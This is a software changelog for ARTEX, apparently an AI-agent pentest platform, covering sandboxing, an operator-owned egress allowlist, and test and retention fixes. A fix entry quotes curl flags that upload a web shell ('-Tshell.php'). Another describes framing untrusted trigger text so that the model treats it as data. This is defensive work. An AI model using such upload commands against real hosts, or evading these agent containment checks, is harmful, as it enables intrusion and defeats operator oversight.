- **O gate vermelho por contentionamento de banco** (onda 14): todos os pacotes de teste apontam para o MESMO Postgres e vários reclamam job de arquivo pelo `ClaimTaskArchiveJob`, que é FIFO sobre a tabela inteira (`ORDER BY requested_at,id`). Com `go test ./...` em paralelo os pacotes se roubam linhas — o gate #10 morreu em `db/TestSideTaskArchiveVersions/1` com "archive snapshot identity/state mismatch", e o mesmo teste passou **3/3 sozinho** e passou em banco novo. O alltests agora roda `-p 1`: medido, não custou parede (perna idêntica em paralelo no gate #7 levou 1619 s; serializada, 1525 s — e o e2e caiu de 108 s para 56 s).
- **…e a corrida voltou de dentro do próprio pacote** (onda 15): com os pacotes serializados, o gate #12 caiu com o MESMO sintoma (`db/TestEvidenceHeadsArchiveRoundTrip`) — a causa residual era `t.Parallel()` dentro do `db` (`task_context_unit_test`) contra um claim FIFO, com todos os testes no mesmo banco `artex`. Agora existe `db.ClaimTaskArchiveByID(ctx, id)`, que ativa **uma** linha específica com compare-and-set no estado (`WHERE id=$1 AND state=$3`: outra mão que tenha tocado a linha falha alto em vez de reativar calado), e as 11 chamadas de teste usam o claim por id. O worker de produção continua no FIFO — e a ordem dele virou teste dedicado (`TestClaimTaskArchiveJobIsFIFO` drena a fila e compara ordem relativa entre as tarefas do teste, porque a suíte compartilhada deixa linha `queued` de terceiros). Gate #13 = FULL_GATE_GREEN.
- **Logs de perna vermelha sem nome de culpado** (ondas 13-14, duas vezes): `grep … | tail -60` mostrava só os últimos pacotes, então os gates #9 e #10 vieram RED sem o teste que falhou impresso. A perna imprime agora os nomes que falharam e o contexto do primeiro antes do resumo.
- **`command -v` aceita UM operando** (onda 14): o smoke gravava `command -v psql mysql redis-cli` e recebia um único caminho com rc=0 — alarme falso de "cliente ausente" à caminho. Uma chamada por ferramenta, e a linha virou prova mensurável: `worker_clients=psql=/usr/bin/psql mysql=/usr/bin/mysql redis-cli=/usr/bin/redis-cli`.
- **O worker para de morrer para sempre num restart de daemon** (onda 17): `artex-worker` era o único serviço do compose sem restart policy — o Docker Desktop reiniciou às 02:41Z de 08/12, todos os serviços voltaram e ele ficou `Exited (255)` por horas com o log vazio (medido: `RestartPolicy=no`). Ganhou `unless-stopped` (paridade com artex/runner/egress) e o container vivo foi alinhado com `docker update`.
- **O teste de bytecode do sandbox estourava o `sun_path`** (onda 17, gate #16c RED): o caminho do socket unix montava em 110 bytes com o sufixo aleatório longo (`TestDockerBackendWorkerPythonBytecodeEnv` + dígitos do `t.TempDir()` + `/001/docker.sock`) e o limite do `sockaddr_un` é 108 — `bind: invalid argument`. Passava nos gates anteriores quando o sufixo tinha menos dígitos; era flake por comprimento, não regressão. O teste passou a usar o `fakeSockDir` curto que o resto do pacote já usava; o rerun mediu **88 PASS** — o único FAIL remanescente (`TestDockerSandboxE2EContainment`, pedindo `STDLIB_CACHED=True`) é da **imagem** do worker, não do teste: a tag viva nem tinha o diretório `/usr/local/lib/artex-pycache` que o Dockerfile compila. O rebuild da imagem antes do gate #17 é o árbitro.

### Changed

- **Estrutura virou medição, não opinião** (onda 15): `server/architecture_test.go` + a tabela *Package structure register* no `ARCHITECTURE.md` — budget de linhas por pacote lido do próprio doc (estourar obriga dividir ou reregistrar com motivo no commit), só `cmd/*` importa `server`, direção de camada baixo→alto com a única exceção registrada (`db` → `sidequestion`: é folha, inverter criaria ciclo) e caça-ciclo no grafo interno. Medido antes de escrever qualquer teste: **0 ciclos**, `cmd/artex` é o único importador de `server` e a razão prod/test está ~1:1 em todo pacote — o god-package não era emaranhado, era **grande**.
- **O browser compartilhado saiu do pacote `server`** (onda 15): nasce o pacote `sharedbrowser/` com **2.123 linhas** — núcleo, cliente CDP, proxy CDP com token por run, pipes unix/other e a preparação do diretório de perfil (regras de symlink/ELOOP incluídas). `server` cai de 41.654 para **39.564** linhas de prod e o budget de 40.000 volta a valer. Handlers HTTP e o invólucro de ferramenta ficaram na raiz de composição (são as metades que precisam ver agent/db/sandbox); as fronteiras foram decididas por acoplamento medido: `sharedbrowser.Executor` (Enabled/UID/GID) em vez de `ExecPrivilege`, `ProcessEnv`/`ApplyCredential` como hooks preenchidos pelo server, `SanitizeProfileScope` exportado porque dois lados usam a mesma regra, e `DefaultSharedBrowserLockTimeout` virando alias de `sharedbrowser.DefaultLockTimeout`. O arquivo de teste foi dividido **junto** com o código: 15 testes brancos do núcleo moveram, os 5 do invólucro ficaram, e o mapeamento `RunInfo` → escopo ganhou teste próprio onde o helper mora.
- **A retenção parou de ter pontos cegos** (onda 17, achado A2): a auditoria mediu tabelas crescendo sem teto — `activity` (8,4 MB / 14.410 linhas), `decision_ledger` (~7 KB por decisão), `conversation_activities` e `side_question_sessions` com **205 MB sem coluna de tempo**. Cada uma ganhou janela própria (`ARTEX_RETENTION_{ACTIVITY,CONVERSATION_ACTIVITIES,DECISION_LEDGER,SIDE_QUESTION}_DAYS`, defaults generosos 30/30/180/45) e `side_question_sessions` ganhou `created_at` (migration 0037 — linhas pré-migração envelhecem a partir do deploy; documentado no OPS). A poda de side-questions é *life-cycle aware*: sessão de task viva (status além de done/timeout, incluída paused) sobrevive por mais velha que seja — memória de trabalho de uma run que pode retomar; as requests cascateiam pela FK.
- **A tabela de rotas saiu do arquivo mais quente do repo** (onda 17, achado A10): as registrations de `apiRoutes()` mudaram **byte-exato** de `server/server.go` (2.865→2.506 linhas) para `server/routes.go` (421), ao lado dos helpers perm-aware que já moravam lá; `server.go` fica com lifecycle/orquestração. O registro de god-files foi recountado na mesma mudança (o teste exige igualdade exata) e o budget do pacote re-medido (42.176/43.000).
- **O proxy CDP tokenizado ganhou teste unitário na camada HTTP** (onda 17, achado A11): `sharedbrowser` estava em 36,3% — o menor do repo entre pacotes com statement. `cdp_proxy_test.go` fixa o que o teste de isolação existente (camada WS) não cobria: lease de outro holder → 403 com o dono passando, autenticação por `Authorization: Bearer`, payload de `/json/version` (a webSocketDebuggerUrl carrega o PRÓPRIO token), `/json/list` vazio, 404 sob prefixo de token, revogação valendo também para HTTP puro e 503 com browser parado. O formato do token (64 hex = 256 bits) está pinado.
- **Polimento pós-auditoria de código da própria onda 17** (08/12): o `/api/metrics` agora mescla lane×model entre perfis de preço numa série única por label set (`artex_llm_priced 0|1` diz quando o custo é piso inferior em vez de zero mentiroso — contrato do cost-ledger honrado), os dois skips silenciosos morreram (traffic e goals/intents logam e pulam em vez de emitir zero inventado), cada nome de métrica emitido ganhou o próprio `# TYPE` (parser estrito não lê mais untyped), labels passaram por um único idiom de escape e a ordem das amostras é determinística (sort). Na retenção: o ANALYZE toca só as tabelas que de fato foram podadas (era cego nas 6 todo tick) e o caso `failed` — task que revive por goal humano — virou comentário + teste pinado. A migration 0037 viveu a saga do checksum: a edição com `IF NOT EXISTS` foi revertida no ato pela regra de publicada-intocável ("must not be edited"); o gate #19 provou que a regra cede quando a edição É o conserto — o caminho de re-abertura parcial do migrate.go reexecuta a migração e o ALTER cru morre em "column already exists". Ela voltou com `IF NOT EXISTS` e os **9 bancos** artex* tiveram o checksum unificado na raiz (`ba4465d0…` = sha256 do arquivo no disco, medido). Letra miúda registrada uma vez: checksum de migração é hash dos **bytes do disco** — um checkout CRLF do Windows troca o hash sozinho, e o remédio em segundos é `git cat-file blob HEAD:<arquivo> > <arquivo>`. O teste do proxy CDP fecha as duas frouxuras apontadas (wsURL por sufixo exato + leak-check do token estrangeiro; i2-403 entre a revogação e o AgentDone). E o `Dockerfile.worker`: `compileall -f` sem `-j0` — sem o `-f` o compileall trata o `__pycache__` in-tree (~129 dirs que a base python já traz) como "up-to-date" e o prefixo sai sem o json (`STDLIB_CACHED=False` no e2e de containment); com o `-j0` os workers paralelos tropeçam nesses dirs somente-leitura (PermissionError, rc=1, árvore parcial de 75 arquivos medida) — serial completa os 1331 da stdlib. A raiz do fantasma da imagem do worker.

- **Onda 11 (pós-auditoria)**: erros silenciosos viraram log/propagação (reopen de hypothesis, watermarks do scheduler, edges de grafo em discovery-gate/capability/gate-constant/tools); intents de summary idêntico sobre intent vivo fazem fold em vez de empilhar (o vocabulário terminal vem do schema — done/blocked/exhausted/stopped/deleted reabrem o replanejamento); sidecars de egress encadeiam a captura no proxy MITM do painel (`ARTEX_CAPTURE_UPSTREAM`) e nascem na rede do painel com fallback para dial direto quando o pai cai ou a rede não existe; egress-guard ganhou readiness (marker + healthcheck + `service_healthy`); guard genérico de ARGs entre `Dockerfile` e `Dockerfile.worker`; túnel de captura consome o head do CONNECT por conta própria (sem deadlock) e preserva o half-close.
- **Onda 12 (polimento final pós-auditorias)**: cobertura nova nos pontos fracos medidos — `cvss` (caminhos de erro, ROUNDUP da spec, bandas de severidade, métricas temporais aceitas-mas-ignoradas), `validators` suqli (todos os desfechos com cliente roteirizado, ordem/cap dos probes, form dos dois primeiros campos, variante booleana, classificação de reação), scheduler (semente de watermarks no primeiro run, guarda de re-seed, fired-set sobrevivendo a restart, JSON corrompido degradando vazio) e retenção/idle-túnel acima. `parsecheck.ps1` órfão removido dos scripts de ops.

- **God-file splits (structural wave)**: `server/findings_api.go`, `chat_api.go`, `settings_api.go`, `traffic_api.go`, `activity_api.go`, `llm_config.go`, `agent_admin_api.go`, `skills_api.go`, `profile_model_api.go` and `agent/tools_overview.go` came out of their monoliths; the remaining oversized files keep a registered exception in `ARCHITECTURE.md` with measured line counts.
- **Release image defaults**: `docker-compose.ghcr.yml` pins `0.7.1` explicitly (opt back into floating images with `ARTEX_IMAGE_TAG=latest`); GHCR carries `v0.7.1` and `latest` for the panel, runner, worker and egress-proxy images.
- Repo-wide `gofmt` normalisation: the CI Linux formatting leg was red on 27 pre-existing tracked files independent of any feature; the whole tree is now formatted and the EOL policy relies on git's `text=auto`.
- **A retenção poda no boot, não só no ticker** (onda 12): o job roda uma vez na subida do painel e depois a cada `ARTEX_RETENTION_INTERVAL_HOURS`; intervalo `0` passa a manter o prune de boot e desligar somente o tick — um host novo (ou parado por várias janelas) converge imediato em vez de esperar 24h. `scripts/verify-deploy.ps1` ganhou a checagem nº 10: perms de `data/payloads` e `data/egress-audit` (`770 root:artex-exec`) + a última linha `[retention]` do log do painel.
- **A paused task no longer times out**: the deadline coordinator kept counting while a task was paused, so a task paused past its deadline (or restored paused after a restart) ran a final planner round and was set to `timeout` before it could be resumed, and after a resume the engine still used the deadline cached before the pause. The coordinator now waits while the task is paused, and resuming refreshes the cached deadline with the paused interval credited back (#1).
- **The empty sandbox egress warning is written once per task start.** In `ARTEX_SANDBOX=required` mode, the warning added in #833 for a task whose scope rows grant no egress was appended again, as an activity and a log line, on every `Engine.Run` call. The engine calls `Run` again on a task that is already running (resume, intent rerun, finding follow-up, goal decomposition, the active-task endpoint), so the activity feed filled up with copies. The check now runs only when the task really starts.
- **Chat bot commands accept their arguments after a line break or a tab.** `parseCommand` split the command from its arguments only at a space, so `/task` followed by a newline and `42` got "Unknown command", and `/task@bot` followed by a newline and `42` was taken as addressed to another bot and ignored. It now splits at the first whitespace character.
- **File sizes just under 1 MB or 1 GB no longer show as "1024.0 KB" or "1024.0 MB".** `formatBytes` moved to the next unit only from 1024, and the one-decimal value rounds up to "1024.0" from 1023.95, so 1,048,575 bytes showed as "1024.0 KB". It now moves to the next unit from 1023.95, as `formatTokens` does for "1000k".
- **Retargeting a task rewrites only the old host, not longer hosts that contain it.** `RetargetTask` replaced every case-insensitive occurrence of the old host in the goal, open goal nodes and constraints, so retargeting `10.0.0.1` also turned `10.0.0.10` into `10.0.0.50`, and `example.com` rewrote `notexample.com` and `example.com.evil.net`. A match is now replaced only when it is not part of a longer host name or address; subdomains such as `api.example.com` still follow the new host. The `[Target: ...]` suffix is also decided on whole hosts, so a goal naming `10.0.0.10` gets it when the new target is `10.0.0.1`.
- **The checkout-build instructions now build the per-task sandbox images.** `artex-worker` and `artex-egress-proxy` are build-only services in `docker-compose.yml` — the runner instantiates one container of each per task from the Docker socket — and a plain `docker compose up -d --build` selects neither, so an install that followed the README quick start, the README and INSTALL.md Option 2, the Docker Desktop note, `docs/OPS.md` or the manual update instructions started a healthy-looking stack whose first task failed with `No such image: artex-egress-proxy:local` and paused as sandbox-unavailable (#900; also the fresh-install repro behind #981). `install.sh` and `update.sh` already built the three images; every documented manual path now shows the same two build commands (`docker compose build artex artex-runner`, then `docker compose --profile build-only build artex-worker artex-egress-proxy`) before `docker compose up -d`, the README's description of `./update.sh` matches what the script runs, and `docs/install-video-script.md` records the corrected commands.
- **A worker repeating one deterministically failing tool call pauses the intent for operator input (#894).** The poll-loop and constant-response guards only fired on successful results, so a worker that kept calling the same tool with the same input and getting the same error — for example a coverage tool answering `record_coverage requires a task context` on a targetless intent — could retry it every turn until the run hit its turn cap, burning tokens without progress. A failure-loop guard now watches worker runs in the shared capture path: it counts error results per (tool, input, error) signature, normalises the input JSON so formatting differences are the same call, and strips the per-call `UNTRUSTED_OUTPUT` nonce before comparing outputs; the budget wrap-up refusal that replaces a refused tool call once the intent's budget is used up does not count, so an exhausted intent settles normally instead of pausing on its own refusals. After the third identical failure the run is cancelled with `ErrFailLoopDetected`, the engine settles the intent as paused and posts an `OPERATOR INPUT REQUESTED` activity naming the tool, so the operator can reply with guidance and the intent resumes from its transcript. A later success on the same call clears its failure count, so an intermittent failure does not accumulate into a pause.
- **The task egress card no longer truncates silently, collides row keys, or answers with the raw database error (#1066).** The card renders the ten newest proxy decisions of the per-task audit tail, but its "Older entries are not shown." notice was tied only to the backend's `entries_truncated` flag — set above 100 entries or 256 KiB — so between 11 and 100 entries the card's own cap hid rows without saying so. The notice now appears whenever anything is hidden, by the backend flag or by the card's cap. Each row's React key was built from the timestamp, host, port, protocol and byte count, so two identical hits in the same timestamp collided; the row's position is part of the key now. And a failed task-scope read returned its raw error text (Postgres messages included) as `scope_error` to the browser; the server now logs it and the card shows a generic label.

### Removed

- **The experimental `php2shell` research skill is removed.** It was export-ignored and never part of the release archives, and its vendored exploit PoCs were not shipped in the Docker image, so the skill was not usable there. The three PoC files are exploit code: they triggered Windows Defender and repeated reports that the repository is a trojan on every checkout, while the skill's analysis stays in the git history and the upstream PoC remains available at `ikow/php2shell-poc` for a lab.
- **Código morto das auditorias G1/G2 (onda 12)**: `SetFactTraffic` no-op ×4 e o tipo `FactTrafficLookup` (a costura compartilhada nunca provou fonte de fato de task — o teste que a chamava agora documenta o negativo), `KindBegin` (root legado sem referência), `GetTaskArchiveByTask`, `GetTaskCategory`, `TaskSources` (exports db sem caller de produção), `evidence.InstallSnapshots` (wrapper fino; o teste migrou para `WithInstalledSnapshots`) e os keys nkey órfãos `IPKey/PortKey/ServiceKey/ParameterKey/TechKey`. `GetRootCA/GetCert` e `sidequestion.BuildRequest` FICARAM: cada um já vive testado (decisão da auditoria "remover ou dar teste"). Migração `0033_drop_dead_indexes.sql` derruba `idx_activity_tool_result_lookup` (3MB, zero scans na janela medida); o índice composto `idx_intercept_pending_status` já cobria o poller — partial index novo seria redundante (medido antes de construir).
- **Permissões apertadas onde importava (audit M1)**: `data/payloads` e `data/egress-audit` saem de 0777 para 0770 root:artex-exec no boot do painel (sidecars continuam escrevendo; o mundo não). O painel segue root de propósito — o modelo de isolamento rebaixa por agente (`ResolveExecPrivilege`), não o container inteiro; não-root total fica declarado como fronteira.

## [0.7.1] - 2026-12-01

### Security

- **Per-task execution sandbox is the default.** `Bash`, custom command and script tools run in a disposable `artex-worker` container created by `artex-runner`, never in the panel container. Stdio MCP servers are not started on the panel in required mode; HTTP and SSE MCP clients keep their existing checks. The worker has uid/gid 10001, a read-only rootfs, `cap-drop ALL`, no key or database mount, only its task workspace, and only an internal task network. A per-task `artex-egress-proxy` enforces a deny-by-default domain and CIDR allowlist with DNS pinning, HTTP/HTTPS CONNECT and SOCKS5, blocks IMDS, RFC1918, loopback, link-local and IPv6 unless explicitly approved, and writes its audit log outside the worker workspace. The runner and the three images are part of `docker-compose.yml`, `docker-compose.ghcr.yml`, `install.sh` and `update.sh`; the release publishes the runner, worker and egress-proxy images beside the panel. `ARTEX_SANDBOX=off` is the explicit, loud degraded mode.
- **The sandbox egress allowlist is operator-owned, not agent-writable.** Migration `0023_task_scope_operator_approval.sql` adds `task_scope.approved_by_operator`. Only operator-approved rows (Task Scope UI, operator-selected companies, operator retarget) grant egress; `add_task_scope`, `insert_assets`, agent-spawned company scope and expanded rows are coverage-only. `WebFetch` and the shared browser use the same policy. Existing `source='manual'` rows are backfilled; goal-derived (`source='agent'`) and auto (`source='auto'`) scopes must be re-approved once in Task Scope. Target-gate approval clears only the tool-call gate, and the denial message says so.
- **Startup is fail-closed and key permissions are enforced.** The isolation self-test stops the server on every platform unless `ARTEX_ALLOW_UNISOLATED=1` is explicitly set. The key directory is tightened to 0700 and existing key files to 0600 at startup, so a host bind mount cannot mask the image permissions.
- **Secret rotation is atomic.** `db.RotateSecretKey`, `artex -rotate-secrets` and `scripts/rotate-secrets.sh` re-encrypt every sealed database value and bump `auth.password_version` in one transaction before the new key is moved into place. Existing sessions are invalidated.
- **Target gate backfill and a real kill switch.** Migration `0022_target_gate_backfill.sql` enables the gate on active scoped tasks that did not opt out, with `tasks.target_gate_opt_out` for the explicit opt-out. `Engine.Pause` and `Engine.BeginDelete` set `PR_SET_CHILD_SUBREAPER` and terminate the executor UID or task descendants from `/proc`; the sandbox kill scans `/proc` for uid 10001 and never trusts agent-writable state, with a container-removal fallback.
- **The panel does not start stdio MCP servers in sandbox mode.** Discovery, startup auto-discovery, the operator refresh path and the Auto agent's `create_mcp` / `update_mcp` tools reject stdio transports while `ARTEX_SANDBOX=required`; an agent-created stdio MCP cannot be launched on the panel at the next restart. HTTP and SSE MCP clients are unchanged. This closes the remaining panel-side local execution path.
- **Chat bridge approval buttons recheck access.** A member removed, a chat unlisted or the bridge disabled while a batch was queued can no longer spend a valid button. The handler re-reads the bridge, refuses when access or the enabled state changed, and the consume statement requires the current `config_version`. Reported privately by @jamesKhor.

### Breaking Changes

- **`ARTEX_SANDBOX=required` by default.** If `artex-runner` is unavailable, ARTEX refuses to start tasks and pauses running tasks, with no local fallback. `ARTEX_SANDBOX=off` is the explicit degraded mode and writes `sandbox=off` into each task event log. The runner needs access to the Docker socket; `install.sh` and `update.sh` generate `ARTEX_RUNNER_TOKEN` and build the runner, worker and egress-proxy images. GHCR users pull the sandbox profile from the same release tag.
- **Existing task scopes need one re-approval.** Operator-entered `source='manual'` scopes are backfilled by migration 0023. Goal-derived and auto-discovered scopes remain coverage-only and must be re-approved once in Task Scope before sandbox egress is granted.

### Credits

The execution-scope gap and its remediation were tracked in public before the November 2026 writeup: #421 and #423 by @youssefmedhatl, #554, #555 and #553 by @renaesop, with the two-sources-of-truth analysis by @Dukotah in #421. The chat bridge advisory was reported by @jamesKhor. The public writeup is by Kevin Joensen. Thank you.

The advisory batch also thanks @p80n-sec, @xfscott, @msegoviag, @Coff0xc, @dhanunjayavuppala, @Mrs-Skelli, @chaitanya0305, @kasparovabi, @LarryStewart2022, @Dev-next-gen, @neoneye, @RIPRODUCTIONS, @ldevbr and @mkilijanek for the reports, and @brixtonpham for the run-budget fix.

### Added

- **The last four `src/lib` test files run in CI**: `activity-merge`, `chat-mentions`, `format` and `http-href` existed and passed, but no `package.json` script named them and the `web` job runs scripts by name, so their 15 assertions could not fail a build. `test:activity-merge`, `test:chat-mentions`, `test:format` and `test:http-href` now match the existing one-script-per-file shape and run in the `web` job; `http-href` is the guard that refuses `javascript:`, `data:` and `vbscript:` URLs before they reach an href (#678).
- **Custom OpenAI-compatible preset in the LLM profile form** (#677): the format selector offers "Custom OpenAI-compatible", which selects the existing `openai` format and shows the expected base-URL shape (`https://<host>/v1`) with a one-line hint. It is UI-only: no vendor host, no schema change, and nothing is prefilled, so an empty base URL keeps the documented public fallback. The preset is re-derived from the saved base URL when a profile reopens, and tests pin the base-URL normalization (bare `/v1`, trailing slash, a pasted `/chat/completions`, whitespace, path prefix, host:port).
- **Opt-in SELinux overlay for bind mounts**: `docker-compose.selinux.yml` layers private `:Z` labels on `./data`, `./keys` and `./skills` for hosts with SELinux enforcing. The base file keeps its unlabelled mounts, so the overlay is opt-in and a shared `:z` label never lets another container read the encryption keys (#632).
- **Browser back and forward across console views** (#641): page navigation is represented in query parameters (`tab`, `view`, `c`, `path`, and the inspector record parameters), so a user action pushes a history entry and back and forward restore the view. The native history API integrates with the Next router and a stable server snapshot keeps the static export working. Inspector payloads stay in memory and are never written to the URL or to browser storage. `npm run test:navigation` covers the history logic and now runs in CI.
- **Remote approvals over a chat bridge** (#642): a bridged chat can now carry an operator approval as one-time buttons instead of waiting for the console. The nonce is stored as a SHA-256 hash in the new `chat_bridge_approvals` table (migration 0019), a button is consumed atomically so a double tap cannot approve twice, and a group chat only sees the approvals of its own bridge.
- **Chat bridge text excerpts are opt-in** (#642): migration 0018 adds `share_text`, default false, so a bridge no longer forwards captured text unless the operator enables it. `SafeText` also strips more secret shapes, including quoted `curl -u` credentials, and the outbound path re-checks that the asker is still a member before delivering.
- **Tampering-hook tests run in CI**: the `web` job now runs `npm run test:tamper-hooks`. The suite existed as a script but no workflow called it, so a regression in the tampering-hook editor's payload and validation handling could merge without failing a check.
- **Opt-in shared browser with live view and take-over**: disabled by default (`-shared-browser` or `ARTEX_SHARED_BROWSER=true` to opt in). When enabled, ARTEX launches Chromium with per-task/per-session isolated profiles under `<data>/browser-profiles/<scope>` and bridges Playwright MCP through an authenticated server-owned CDP proxy (using `--remote-debugging-pipe` on Unix so Chromium exposes no unauthenticated DevTools TCP port to agent `Bash`). **Function → Browser** shows the tab live and lets the operator take over for CAPTCHA/2FA/login with a configurable operator lock timeout (`-shared-browser-lock-timeout` / `ARTEX_SHARED_BROWSER_LOCK_TIMEOUT`, default `15m`). With traffic capture on, Chromium trusts only the recording proxy CA SPKI pin (`--ignore-certificate-errors-spki-list`) rather than disabling TLS verification globally, and no anti-bot stealth flags (`AutomationControlled` or `HeadlessChrome` UA rewrite) are used.
- **Preinstalled Python packages for agent scripts**: `requests`, `beautifulsoup4`, `lxml`, `urllib3`, `pyyaml`, `jinja2`, `colorama` and `tqdm` are preinstalled in the runtime image with pinned versions so agent-generated scripts run without runtime pip downloads.

- **Pentest knowledge pack**: the planner and the workers can call a read-only `knowledge_lookup` tool to resolve a MITRE ATT&CK technique, an OWASP WSTG test or a CWE weakness by id or keyword, and cite the id in findings and facts. The pack is generated from the official sources by `scripts/knowledge/build.py`, with the source URL, license, retrieval date and source SHA-256 recorded, keeps its own licenses in `knowledge/NOTICE` and `knowledge/licenses`, and is embedded in the binary, so no network is needed at runtime. Descriptions are capped and each entry carries the canonical URL (#521).
- **LLM profile prices in the settings dialog** (follow-up to #70): the profile dialog has inputs for the four cost-ledger prices (EUR per 1M tokens), and the profile list returns them. Before this, prices could only be set through the API, and saving the profile from the UI reset them to zero because the dialog never sent them. A negative price is stored as unset, and an API save that leaves a price out keeps the stored value.
- **Wildcard domains in asset scope**: a scope line such as `*.example.com`, the way bug bounty programs write a domain and its subdomains, is accepted in company and task asset scope and stored as the `example.com` domain rule, which already covers its subdomains. A URL form (`https://*.example.com/`) works too. The wildcard is accepted only on a registrable domain: `*.api.example.com`, `*.co.uk` and `*.<IP>` are still rejected, because no rule covers only a subdomain's subdomains (#519).
- **Stream viewer direction filter** (follow-up to #380): the Traffic detail's Stream tab can show all messages, client-to-server messages or server-to-client messages. Pagination and refresh keep the selected direction, changing the filter resets the list, and opening another exchange resets the direction to all. Recording-limit warnings remain visible but are excluded from the displayed message counts.
- **Security response headers on every response**: `X-Content-Type-Options: nosniff`, a same-origin referrer policy, `X-Frame-Options: SAMEORIGIN` and a `frame-ancestors 'self'` CSP are now set by one wrapper around the whole handler tree, so the JSON API carries them too; previously only the console route did. Console documents additionally get `Permissions-Policy` and COOP/CORP. `Strict-Transport-Security` is sent only when the request is known to be HTTPS: directly over TLS, or via `X-Forwarded-Proto: https` from a peer in `ARTEX_TRUSTED_PROXIES`, so a direct client cannot claim HTTPS on its own. The README reverse-proxy recipe now starts with an 80 to 443 redirect.
- **Global company switcher**: the sidebar header carries a company picker (search, an explicit "all companies", the asset count). It persists per browser and narrows these views on the server: the findings list, grouped view, asset tree and stat cards (`GET /api/exploration/findings`, `/groups`, `/asset-tree`, `/stats` take `company`), the dashboard findings panels (same list endpoint), the task list (`GET /api/tasks?company=`), the traffic list (`GET /api/traffic?company=`, the hosts the company owns) and the asset tabs (`GET /api/assets?company_id=`, plain and DSL path; the company clause is ANDed outside the compiled DSL). A finding belongs to a company through its live assets. A finding with no live asset belongs to a company only when its task is scoped to that company (`task_scope` kind `company`); otherwise it shows under "all companies" only. An unknown or non-numeric company id returns nothing (#425).
- **Go vulnerability scanning in CI**: every push and pull request runs the official `govulncheck` action against packages reachable from `./...`, using the Go version declared by `go.mod`. Run the same check locally with `./scripts/verify.sh --security`.

### Fixed
- **The darwin and windows release binaries build again**: `server/killswitch_unix.go` called the Linux `prctl` from a `//go:build unix` file, so the darwin build of the release failed while the Linux CI stayed green. The call moved to a linux-only file with a no-op for the other unix targets, and CI now cross-compiles darwin and windows.
- **The installer checks the container engine before building** (#742): a fresh install could build all four images and then fail with an unhealthy runner when the Docker CLI answered from a socket the runner does not mount. `install.sh` and `update.sh` now verify that the engine is reachable and that its socket is available at the mounted path, and stop with the engine error before the build.
- **Startup isolation self-test verifies secret opens under each probe identity and reports file metadata**: `fileToolIsolationFailures` and `checkIsolationAsExecutor` now open every protected target directly with `O_RDONLY|O_NONBLOCK|O_NOCTTY` (avoiding a server-identity `os.Stat` pre-check and never blocking on FIFOs), report the opened descriptor's `mode`, `uid` and `gid`, and surface unexpected open errors such as symlink loops (#700).
- **The panel executor uid/gid 10001 has a named `artex-exec` passwd/group entry**: programs that look up their own user, such as ssh-based stdio MCP servers, refuse to start without one. The worker image already had `exec` (10001:10001) with `/home/exec` and `/bin/bash`; the panel image now defines `artex-exec` (`/app/data/exec-home`, `/usr/sbin/nologin`). A custom `-exec-uid` still needs its own entry (#708).
- **Attached curl body flags no longer bypass the stateful target guard**: `ClassifyHTTPAction` required a separator after `-d`, `-F` and `-T`, but curl takes the value fully attached, so `curl -dfoo=1`, `-Tshell.php` and `-Ffile=@payload` were classified read-only. That skipped the pre-mutation baseline gate and let `RecordStatefulReadOnly` store the mutation itself as the host's read-only baseline, a fail-open on a safety invariant. The attached forms are now mutating, including a spaced value (`-T shell.php`), while `-D` (dump headers), `-f`, `-o` and wget's `-T` timeout stay read-only. A body flag inside a multi-letter cluster (`-sSd...`) is still not detected.
- **The chat agent filter no longer keeps a thread from another agent open**: switching the filter left the previously selected conversation in place, so a thread started with one agent could still be read while the filter showed another, and the draft could pick the wrong agent. The selection is now cleared when it does not belong to the new filter, and the draft uses the filtered agent. `npm run test:chat-filter` covers both helpers and now runs in CI.
- **Session tokens are no longer accepted from a URL query string**: the SSE, log and browser endpoints accepted `?token=`, which put a console JWT into browser history, proxy logs and `Referer` headers. Those endpoints now require the same Bearer header as the rest of the API; the console uses a `fetch` based SSE reader, the client-written auth cookie is gone, and the same-origin CORS preflight allows `Authorization` and `Last-Event-ID`. Login and uploads no longer carry a token in the URL either (#660).
- **CORS answers only the console's own origin**: the middleware reflected the request `Origin` without checking it, so any site could read cross-origin responses with a victim's cookie. It now reflects only an exact origin match and sends `Vary: Origin`; a mismatched `Sec-Fetch-Site` no longer causes a foreign origin to be allowed (#633). The one exception is a loopback Origin against a loopback target, so the `next dev` console on another local port keeps its live streams; the check requireAuth applies to cookie writes stays strict.
- **Task text and untrusted fields are quoted in logs**: `createTask` logged the description and goal raw, so a CR/LF in either could forge log lines. They and the sibling reason/URL lines in the engine, timeout, fingerprint and traffic-rewrite logs are now quoted with `%q` (#658).
- **Trigger payloads are framed as untrusted data**: finding, goal and tool-trigger text reached the scheduler prompt without a boundary, so a finding title could be read as instructions. Each payload is wrapped in nonce-tagged `ARTEX_DATA` markers that the model is told to treat as data (#659).
- **Host rate limits use one canonical key**: `http://Host:80`, `https://host/`, `[::1]` and its expanded form, and IDNA/punycode spellings of the same host counted as different buckets, so the per-host limits could be evaded by respelling the URL. Scheme case is normalized before the default port is applied, and the key is built from the unmapped address, its ASCII form and the normalized port (#657).
- **DSN password redaction fails closed**: values with escaped quotes or backslashes, and keyword/value DSNs, could survive `config.Redact` and reach a log. Redaction now handles escaping and, on a malformed `postgres://` URL, redacts the whole string instead of falling back to the keyword form (#656).
- **Stored LLM credentials stay bound to their proxy route**: `testLLM` checked the route but `listLLMModels`, `setLLM` and profile save did not, so a caller could point a stored key at an attacker-chosen proxy and receive it. All four paths now compare scheme, host and port before using a stored credential (#661).
- **MCP HTTP clients refuse internal addresses**: the client dialed whatever URL was configured, with the environment proxy, so an MCP server URL could reach loopback, the cloud metadata endpoints, link-local or an IPv6 NAT64 form of any of them. A dial-time guard rejects those ranges unless `ARTEX_MCP_ALLOW_LOCAL` is set, and the proxy is disabled for these clients (#631).
- **LLM failover charges the response budget against the context window**: the window filter sized only the prompt, so a profile whose window held the prompt but not `max_tokens` was still tried. The provider rejects that call with a 400, and a 400 never fails over (a malformed request fails identically everywhere), so the call failed outright instead of moving to a profile that can hold prompt and response. The estimate now adds the request's `max_tokens`, and a member that cannot hold both is skipped; when every member is skipped the chain head is still tried, as before.
- **Inserted assets trigger the async enrichment again**: `ToolSet.enrich` was assigned by `SetEnrich` and passed all the way from the manager, but no tool ever read it, so the enrichment engine started, was paced by the noise profile, was covered by tests, and never received a job: an inserted domain was never resolved and an inserted HTTP service was never probed. `insert_assets` now hands each written asset to the engine (domain → DNS resolve, HTTP service → probe), after the intercept gate and only for a row that was actually written. Both ingest tools call `insert_assets`, so scanned assets are covered too.

